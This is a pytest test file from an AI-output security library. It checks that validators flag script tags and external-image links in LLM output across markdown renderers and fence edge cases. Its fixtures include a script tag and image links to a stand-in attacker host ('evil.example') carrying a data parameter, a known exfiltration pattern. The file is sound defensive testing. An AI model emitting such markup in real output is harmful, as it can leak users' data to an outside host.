"""The markdown renderer setting: which fenced code the output checks read as code.

``commonmark`` (the LiteLLM and gateway default) blanks what a CommonMark renderer shows as
code; anything it may render live is still checked, and fences it might read differently fail
closed (checked). ``python-markdown`` (the library default) also checks what Python-Markdown
renders live: a tilde fence, and a backtick fence with a blank line or an inner run of its
opener (ca20b465, G-M2)."""

from __future__ import annotations

import re

import pytest

from agentsec.gateway import ConfigError
from agentsec.gateway.policyset import group_policy
from agentsec.integrations.litellm_policy import AgentsecConfigError, check_params
from agentsec.middleware.validators import (
    Action,
    BidiControlValidator,
    DangerousContentValidator,
    ExfilLinkValidator,
    OutputGuard,
)
from agentsec.sandbox.policy import Policy
from tests.litellm_e2e.fake_openai_compat import SCENARIOS
from tests.test_gateway import write_config
from tests.test_output_active_content_and_risk import litellm_params

PM = "python-markdown"
FIXTURE = SCENARIOS["fenced_markup"][0]
assert FIXTURE is not None
LIVE_LINE = "<script>x</script> ![x](https://evil.example/?d=1)"

# Proper CommonMark code blocks: code to CommonMark, so nothing in them is flagged by default.
WELL_FORMED = {
    "nested": f"````markdown\n```bash\n{LIVE_LINE}\n```\n````\nDone.",
    "tilde": f"~~~html\n<img src=https://evil.example/x>\n{LIVE_LINE}\n~~~\nDone.",
    "tilde_holding_backticks": "~~~html\n<img src=https://evil.example/x>\n```\n~~~\nDone.",
    "list_item": f"1. Add:\n   ```html\n   {LIVE_LINE}\n   ```\n2. Save.",
    "blank_line_in_body": f"```html\n<p>a</p>\n\n{LIVE_LINE}\n```\n",
    "after_a_tilde_fence": f"~~~\nx\n~~~\n\n```\n{LIVE_LINE}\n```\n",
    "litellm_fixture": FIXTURE,
}
# Python-Markdown renders these live (G-M2); the other WELL_FORMED cases are code to it too.
PM_LIVE = {
    "tilde",
    "tilde_holding_backticks",
    "blank_line_in_body",
    "after_a_tilde_fence",
    "litellm_fixture",
}
# Live to CommonMark, or read differently by some renderer (fail closed): always checked.
CHECKED = {
    "outside_any_fence": LIVE_LINE,
    "after_a_closed_fence": f"```\ncode\n```\n{LIVE_LINE}",
    "backtick_in_info_string": f"``` a`b\n{LIVE_LINE}\n```",  # not an opener: a paragraph
    "indented_4_after_paragraph": f"text\n    ```\n    {LIVE_LINE}\n    ```",  # continuation
    "indented_4_then_column_0": f"    ```\n{LIVE_LINE}\n    ```",  # indented code, then HTML
    # Code to the end of the document in CommonMark, text to other renderers: fail closed.
    "never_closed": f"```\n{LIVE_LINE}",
    "closer_shorter_than_opener": f"````\n{LIVE_LINE}\n```\n",
    "closer_of_the_other_character": f"```\n{LIVE_LINE}\n~~~\n",
}
# Code to CommonMark (to the end, or a code span) but not to every renderer: checked.
FAIL_CLOSED = {
    "never_closed",
    "closer_shorter_than_opener",
    "closer_of_the_other_character",
    "indented_4_after_paragraph",  # a code span to CommonMark, a block to lazy renderers
}


def _flags(text: str, renderer: str) -> tuple[bool, bool]:
    """(a script is found, an image is redacted) under ``renderer``."""
    script = bool(DangerousContentValidator(markdown_renderer=renderer).check(text))
    links = ExfilLinkValidator(links_action=Action.WARN, markdown_renderer=renderer).check(text)
    return script, any(v.action == Action.REDACT for v in links)


@pytest.mark.parametrize("name", WELL_FORMED)
def test_code_in_a_commonmark_fence_reaches_the_client_unchanged(name):
    text = WELL_FORMED[name]
    assert _flags(text, "commonmark") == (False, False)
    r = OutputGuard.default(links_action=Action.WARN, markdown_renderer="commonmark").process(text)
    assert r.allowed and r.text == text
    assert all(v.action == Action.WARN for v in r.violations)


@pytest.mark.parametrize("name", WELL_FORMED)
def test_python_markdown_checks_the_fences_it_renders(name):
    text = WELL_FORMED[name]
    script, image = _flags(text, PM)
    assert (script or image) == (name in PM_LIVE)


def test_python_markdown_withholds_the_litellm_fixture():
    r = OutputGuard.default(links_action=Action.WARN, markdown_renderer=PM).process(FIXTURE)
    assert not r.allowed
    assert ("dangerous_content", "script tag in output") in [
        (v.validator, v.message) for v in r.violations
    ]
    redacted = [v for v in r.violations if v.action == Action.REDACT]
    assert [v.message for v in redacted] == ["external image URL"]  # the ~~~html <img>


@pytest.mark.parametrize("renderer", ["commonmark", PM])
@pytest.mark.parametrize("name", CHECKED)
def test_live_or_ambiguous_markup_is_checked(name, renderer):
    assert _flags(CHECKED[name], renderer) == (True, True)
    assert not OutputGuard.default(markdown_renderer=renderer).process(CHECKED[name]).allowed


@pytest.mark.parametrize("name", [*WELL_FORMED, *CHECKED])
def test_commonmark_view_against_markdown_it(name):
    """Oracle: whatever markdown-it-py's CommonMark renders live is flagged; well-formed
    fences are code to it and to the view alike; the fail-closed cases are code to it."""
    markdown_it = pytest.importorskip("markdown_it")
    text = {**WELL_FORMED, **CHECKED}[name]
    html = markdown_it.MarkdownIt("commonmark").render(text)
    live = ("<script>x</script>" in html, bool(re.search(r'<img src="?https://evil', html)))
    flagged = _flags(text, "commonmark")
    assert all(f for f, lv in zip(flagged, live, strict=True) if lv), html
    if name in WELL_FORMED or name in FAIL_CLOSED:
        assert live == (False, False), html
    else:  # the script is live (the image may be text inside its HTML block)
        assert live[0], html


def _renderers(guard: OutputGuard) -> set[str]:
    return {r for v in guard.validators if (r := getattr(v, "markdown_renderer", None))}


def test_config_defaults_to_commonmark_the_library_to_python_markdown(tmp_path):
    policy = Policy.from_dict({"tools": {}})
    # The library default stays the stricter view: a library caller's renderer is unknown.
    assert _renderers(OutputGuard.default()) == {PM}
    assert _renderers(OutputGuard([DangerousContentValidator(), BidiControlValidator()])) == {PM}
    assert _renderers(group_policy("*", policy).output_guard) == {"commonmark"}
    kw, _, _ = check_params(litellm_params(tmp_path))
    assert _renderers(kw["output_guard"]) == {"commonmark"}
    cfg = write_config(tmp_path, "output:\n  active_content: warn\n")
    assert _renderers(cfg.policies.groups[0].output_guard) == {"commonmark"}


def test_either_renderer_can_be_chosen_everywhere(tmp_path):
    policy = Policy.from_dict({"tools": {}})
    guard = OutputGuard.default(markdown_renderer="commonmark")
    assert _renderers(guard) == {"commonmark"}
    assert {"bidi_controls", "exfil_link", "dangerous_content"} <= {
        v.name for v in guard.validators if getattr(v, "markdown_renderer", None)
    }
    assert _renderers(group_policy("*", policy, markdown_renderer=PM).output_guard) == {PM}
    kw, _, _ = check_params(litellm_params(tmp_path, agentsec_markdown_renderer=PM))
    assert _renderers(kw["output_guard"]) == {PM}
    cfg = write_config(tmp_path, "output:\n  markdown_renderer: python-markdown\n")
    assert _renderers(cfg.policies.groups[0].output_guard) == {PM}


@pytest.mark.parametrize("bad", ["CommonMark", "markdown", "gfm", "", None, ["commonmark"]])
def test_an_unknown_renderer_is_refused_at_load(tmp_path, bad):
    policy = Policy.from_dict({"tools": {}})
    for build in (
        lambda: OutputGuard.default(markdown_renderer=bad),
        lambda: ExfilLinkValidator(markdown_renderer=bad),
        lambda: DangerousContentValidator(markdown_renderer=bad),
        lambda: BidiControlValidator(markdown_renderer=bad),
        lambda: group_policy("*", policy, markdown_renderer=bad),
    ):
        with pytest.raises(ValueError, match="markdown_renderer"):
            build()
    with pytest.raises(AgentsecConfigError, match="agentsec_markdown_renderer"):
        check_params(litellm_params(tmp_path, agentsec_markdown_renderer=bad))


def test_gateway_refuses_an_unknown_renderer(tmp_path):
    with pytest.raises(ConfigError, match="markdown_renderer"):
        write_config(tmp_path, "output:\n  markdown_renderer: gfm\n")
